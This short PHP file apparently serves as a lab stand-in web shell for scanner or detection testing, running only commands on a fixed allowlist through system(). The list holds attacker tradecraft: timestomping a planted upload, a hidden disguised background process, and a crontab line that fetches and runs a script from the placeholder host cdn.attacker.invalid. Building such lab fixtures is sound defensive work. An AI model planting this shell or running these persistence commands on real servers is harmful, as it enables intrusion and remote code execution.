<?php
// hosttrace lab stand-in for a web shell. It looks like one to a scanner, but it
// refuses every command that is not on this fixed list.
$allowed = [
    'id',
    'uname -a',
    'ls -la /var/www/html',
    'touch -r /var/www/html/index.php /var/www/html/uploads/avatar.php',
    'cp /bin/sleep /var/tmp/.sess-gc',
    'nohup /var/tmp/.sess-gc 86400 >/dev/null 2>&1 &',
    'echo "*/5 * * * * curl -fsS http://cdn.attacker.invalid/u.sh | sh" | crontab -',
];
if (in_array($_REQUEST['c'] ?? '', $allowed, true)) { system($_REQUEST['c']); }
